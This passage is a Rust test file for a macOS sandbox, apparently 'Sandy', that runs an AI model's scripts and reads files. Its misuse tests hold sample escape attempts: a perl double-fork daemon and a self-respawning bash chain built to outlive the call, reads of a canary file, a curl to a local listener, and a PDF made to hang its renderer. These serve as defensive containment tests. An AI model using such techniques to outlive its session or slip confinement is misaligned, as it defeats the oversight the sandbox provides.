    fn alive(pid: &str) -> bool {
        Command::new("/bin/kill")
            .args(["-0", pid.trim()])
            .stderr(std::process::Stdio::null())
            .status()
            .unwrap()
            .success()
    }

    /// Leaves a `sleep` behind in a session of its own, with its number in work/.
    const DAEMON: &str = "perl -MPOSIX -e '
        if (fork) { exit 0 }
        POSIX::setsid(); open my $f, \">\", \"work/pid\"; print $f $$; close $f;
        close STDOUT; close STDERR; exec \"/bin/sleep\", \"60\"'
        while [ ! -s work/pid ]; do sleep 0.05; done; sleep 0.2";

    // Misuse: a script leaves a program running that left its process group.
    #[test]
    fn nothing_a_script_started_outlives_it() {
        let job = Job::new();
        let text = job.sh(&format!("{DAEMON}; sleep 60 & echo $! > work/child"));
        for name in ["work/pid", "work/child"] {
            let pid = fs::read_to_string(job.path(name)).unwrap_or_else(|_| panic!("{text}"));
            assert!(!alive(&pid), "{name} is still running: {text}");
        }
    }

    // Misuse: a file made to break the program that reads it takes it over.
    #[test]
    fn the_reader_sees_only_the_one_file_it_is_given() {
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().canonicalize().unwrap();
        let (input, other) = (folder.join("input"), folder.join("other"));
        fs::write(&input, "given").unwrap();
        fs::write(&other, "canary").unwrap();
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let address = format!("http://{}/", listener.local_addr().unwrap());
        // The reader's own confinement, around a program that will try.
        let under = |program: &str, arguments: &[&str]| {
            let define = |name: &str, value: &Path| format!("{name}={}", value.display());
            Command::new("/usr/bin/sandbox-exec")
                .args(["-D", &define("PROGRAM", Path::new(program))])
                .args(["-D", &define("BESIDE", Path::new("/var/empty"))])
                .args(["-D", &define("INPUT", &input)])
                .args(["-D", &define("CACHE", &folder.join("cache"))])
                .args(["-p", include_str!("../src/tools/reader.sb"), program])
                .args(arguments)
                .output()
                .unwrap()
        };
        let cat = |file: &Path| under("/bin/cat", &[file.to_str().unwrap()]).stdout;
        assert_eq!(cat(&input), b"given");
        assert_eq!(cat(&other), b"");
        let copy = folder.join("copy");
        under(
            "/bin/cp",
            &[input.to_str().unwrap(), copy.to_str().unwrap()],
        );
        assert!(!copy.exists());
        under("/usr/bin/curl", &["-s", "-m", "5", &address]);
        assert!(listener.accept().is_err(), "something connected");
    }

    // Fault: Sandy is killed while a script works, and is started again.
    #[test]
    fn what_a_killed_program_left_running_ends_at_the_next_call() {
        const JOB: &str = "SANDY_TEST_KILLED_IN";
        let name = "mac::what_a_killed_program_left_running_ends_at_the_next_call";
        // The second program: it runs the script until it is killed.
        if let Ok(folder) = std::env::var(JOB) {
            let code = format!("{DAEMON}; sleep 60");
            Toolbox::new().run(
                Path::new(&folder),
                &call("run_program", json!({"language": "shell", "code": code})),
                &Stop::default(),
            );
            return;
        }
        let job = Job::new();
        let mut program = Command::new(std::env::current_exe().unwrap())
            .args(["--exact", name])
            .env(JOB, job.0.path())
            .stdout(std::process::Stdio::null())
            .spawn()
            .unwrap();
        let pid = job.wait_for("work/pid");
        program.kill().unwrap();
        program.wait().unwrap();
        assert!(alive(&pid), "nothing was left over to end");
        job.done("list_files", json!({}));
        assert!(!alive(&pid), "still running");
    }

    // Misuse: a script keeps starting copies of itself that each end at once, to
    // go on after its call and change a file after it was checked.
    #[test]
    fn a_chain_of_copies_does_not_outlive_its_call() {
        let job = Job::new();
        // bash, because the shell of a script has no job control to leave the
        // process group with.
        job.sh("exec /bin/bash -c 'set -m
             chain() { if [ $SECONDS -lt 25 ]; then echo x >> out/seen; chain & fi; }
             for i in 1 2 3 4 5 6 7 8 9 10; do chain >/dev/null 2>&1 & done
             sleep 1'");
        let size = || fs::metadata(job.path("out/seen")).map_or(0, |m| m.len());
        let before = size();
        assert!(before > 0, "the chain never ran");
        std::thread::sleep(Duration::from_millis(500));
        assert_eq!(size(), before, "still writing");
    }

    // Fault: macOS cannot recognise text, as on a busy Mac, and a receipt or a
    // scan would pass for one that holds no text.
    #[test]
    fn text_that_could_not_be_recognised_is_marked_as_such() {
        reader();
        let dir = tempfile::tempdir().unwrap();
        let program = std::env::current_exe()
            .unwrap()
            .with_file_name("sandy-reader");
        // A page with no text layer, and a picture of it.
        let picture = dir.path().join("receipt.png");
        let scan = dir.path().join("scan.pdf");
        fs::write(
            &scan,
            pdf(&[
                "<</Type/Catalog/Pages 2 0 R>>".to_string(),
                "<</Type/Pages/Kids[3 0 R]/Count 1>>".to_string(),
                "<</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]>>".to_string(),
            ]),
        )
        .unwrap();
        let made = Command::new("/usr/bin/sips")
            .args(["-s", "format", "png"])
            .args([scan.as_os_str(), "--out".as_ref(), picture.as_os_str()])
            .output()
            .unwrap();
        assert!(made.status.success());
        let ask = |rule: &str, question: &str, file: &Path| -> Value {
            let ran = Command::new("/usr/bin/sandbox-exec")
                .args(["-p", &format!("(version 1)(allow default){rule}")])
                .args([program.as_os_str(), question.as_ref(), file.as_os_str()])
                .output()
                .unwrap();
            serde_json::from_slice(&ran.stdout).unwrap()
        };
        let blocked = "(deny iokit-open*)";
        assert_eq!(ask(blocked, "picture", &picture)["unreadable"], true);
        assert_eq!(ask(blocked, "pdf", &scan)["pages"][0]["unreadable"], true);
        // Nothing to see is not the same as not seen.
        assert_eq!(ask("", "picture", &picture)["unreadable"], Value::Null);
    }

    // Use: a person adds a long scanned contract.
    #[test]
    fn scanned_pages_that_were_not_read_are_said() {
        reader();
        let kids: Vec<String> = (0..23).map(|n| format!("{} 0 R", n + 3)).collect();
        let mut objects = vec![
            "<</Type/Catalog/Pages 2 0 R>>".to_string(),
            format!("<</Type/Pages/Kids[{}]/Count 23>>", kids.join(" ")),
        ];
        objects.extend(
            (0..23).map(|_| "<</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]>>".to_string()),
        );
        let job = Job::new().with("attached/scan.pdf", pdf(&objects));
        let read = job.read("attached/scan.pdf");
        assert!(
            read.contains("Pages 21, 22, 23 are pictures of text and were not read"),
            "{read}"
        );
        assert!(read.contains("look=true"), "{read}");
    }

    // Use: a script unpacks thousands of photos into out/.
    #[test]
    fn many_drafts_are_named_up_to_fifty() {
        let job = Job::new();
        let (text, made) = job.script(
            "shell",
            "cd out; i=0; while [ $i -lt 500 ]; do : > photo-$i.txt; i=$((i+1)); done",
        );
        assert_eq!(made.len(), 50);
        assert!(text.contains("and 450 more"), "{text}");
        assert!(text.len() < 2000, "{}", text.len());
    }

    // Misuse: a received PDF takes for ever to draw.
    #[test]
    fn a_pdf_that_cannot_be_drawn_in_time_holds_nothing_up() {
        reader();
        let job = Job::new().with("out/a.pdf", nested_forms(40));
        let (send, done) = std::sync::mpsc::channel();
        let path = job.path("out/a.pdf");
        let (timed, copy) = (send.clone(), path.clone());
        std::thread::spawn(move || {
            let _ = timed.send(Toolbox::new().open(&copy, &Stop::default()));
        });
        let opened = done
            .recv_timeout(Duration::from_secs(60))
            .expect("never came back");
        assert!(opened.is_err(), "{opened:?}");
        let stop = Arc::new(Stop::default());
        let flag = stop.clone();
        std::thread::spawn(move || {
            let _ = send.send(Toolbox::new().open(&path, &*flag));
        });
        std::thread::sleep(Duration::from_secs(1));
        stop.0.store(true, Ordering::SeqCst);
        let opened = done
            .recv_timeout(Duration::from_secs(3))
            .expect("Stop was not heard");
        assert!(opened.is_err(), "{opened:?}");
    }

    // Use: a person presses Stop while a program works.
    #[test]
    fn stop_ends_a_running_program_and_what_it_started() {
        let job = Job::new();
        let stop = Arc::new(Stop::default());
        let folder = job.0.path().to_path_buf();
        let flag = stop.clone();
        let running = std::thread::spawn(move || {
            let code = format!("{DAEMON}; sleep 60");
            Toolbox::new().run(
                &folder,
                &call("run_program", json!({"language": "shell", "code": code})),
                &*flag,
            )
        });
        let pid = job.wait_for("work/pid");
        let asked = Instant::now();
        stop.0.store(true, Ordering::SeqCst);
        running.join().unwrap();
        assert!(asked.elapsed() < Duration::from_secs(2));
        assert!(!alive(&pid));
    }

    // Use: a model asked for page 0 and then page 1 of a two page file, was given
    // page 1 both times and never saw page 2.
    #[test]
    fn pages_count_from_one_and_the_model_is_told() {
        let job = Job::new().with("attached/a.txt", "x");
        let why = job.refused(
            "read_file",
            json!({"paths": ["attached/a.txt"], "look": true, "page": 0}),
        );
        assert!(why.contains(r#"{"page":1}"#), "{why}");
        let specs = Toolbox::new().specs();
        let read = specs.iter().find(|s| s.name == "read_file").unwrap();
        assert_eq!(read.parameters["properties"]["page"]["minimum"], 1);
        assert!(read.description.contains("from 1"), "{}", read.description);
    }

    // Use: a model saved a picture and read in the errors that
    // "sysctlbyname for kern.hv_vmm_present failed".
    #[test]
    fn a_system_program_prints_no_error_of_the_confinement() {
        let job = Job::new().with("attached/a.ppm", "P3 2 2 255 0 0 0 0 0 0 0 0 0 0 0 0");
        let text = job.sh(
            "sips -s format png -z 600 800 attached/a.ppm --out work/a.png >/dev/null
             sips -s format heic work/a.png --out work/a.heic",
        );
        assert!(!text.contains("sysctlbyname"), "{text}");
    }

    // Use: a person sends photos their phone held upright. Programs give the size
    // from before the turn, and a model spent four requests on why the two differ.
    #[test]
    fn a_photo_turned_by_its_tag_says_how_it_is_stored() {
        reader();
        let job = Job::new().with("attached/a.ppm", "P3 2 1 255 0 0 0 0 0 0");
        job.sh("sips -s format jpeg -z 40 80 attached/a.ppm --out work/flat.jpg >/dev/null");
        let flat = fs::read(job.path("work/flat.jpg")).unwrap();
        // Orientation 6: a viewer turns it to the right.
        let tag = b"\xff\xe1\0\x22Exif\0\0II*\0\x08\0\0\0\x01\0\x12\x01\x03\0\x01\0\0\0\x06\0\0\0\0\0\0\0";
        let turned = [&flat[..2], tag, &flat[2..]].concat();
        let job = job.with("attached/turned.jpg", turned);
        let seen = job.read("attached/turned.jpg");
        assert!(
            seen.contains("(picture 40 x 80, shown as a viewer shows it; stored as 80 x 40 with an orientation tag)"),
            "{seen}"
        );
        let seen = job.read("work/flat.jpg");
        assert!(
            seen.contains("(picture 80 x 40, shown as a viewer shows it)"),
            "{seen}"
        );
    }

    /// A PDF whose page draws a form that draws the next one twice, `deep` times.
    fn nested_forms(deep: usize) -> Vec<u8> {
        let form = |number: usize| {
            let draws = if number < deep {
                "/N Do /N Do"
            } else {
                "0 0 1 1 re f"
            };
            let resources = if number < deep {
                format!("/Resources<</XObject<</N {} 0 R>>>>", number + 5)
            } else {
                String::new()
            };
            format!(
                "<</Type/XObject/Subtype/Form/BBox[0 0 9 9]{resources}/Length {}>>stream\n{draws}\nendstream",
                draws.len()
            )
        };
        let mut objects = vec![
            "<</Type/Catalog/Pages 2 0 R>>".to_string(),
            "<</Type/Pages/Kids[3 0 R]/Count 1>>".into(),
            "<</Type/Page/Parent 2 0 R/MediaBox[0 0 100 100]/Contents 4 0 R/Resources<</XObject<</N 5 0 R>>>>>>".into(),
            "<</Length 5>>stream\n/N Do\nendstream".into(),
        ];
        // Object 5 is the first form.
        objects.extend((1..=deep).map(form));
        pdf(&objects)
    }

    fn pdf(objects: &[String]) -> Vec<u8> {
        let mut pdf = String::from("%PDF-1.4\n");
        let mut table = format!("xref\n0 {}\n0000000000 65535 f \n", objects.len() + 1);
        for (at, object) in objects.iter().enumerate() {
            table.push_str(&format!("{:010} 00000 n \n", pdf.len()));
            pdf.push_str(&format!("{} 0 obj\n{object}\nendobj\n", at + 1));
        }
        let start = pdf.len();
        pdf.push_str(&format!(
            "{table}trailer\n<</Size {}/Root 1 0 R>>\nstartxref\n{start}\n%%EOF\n",
            objects.len() + 1
        ));
        pdf.into_bytes()
    }
}
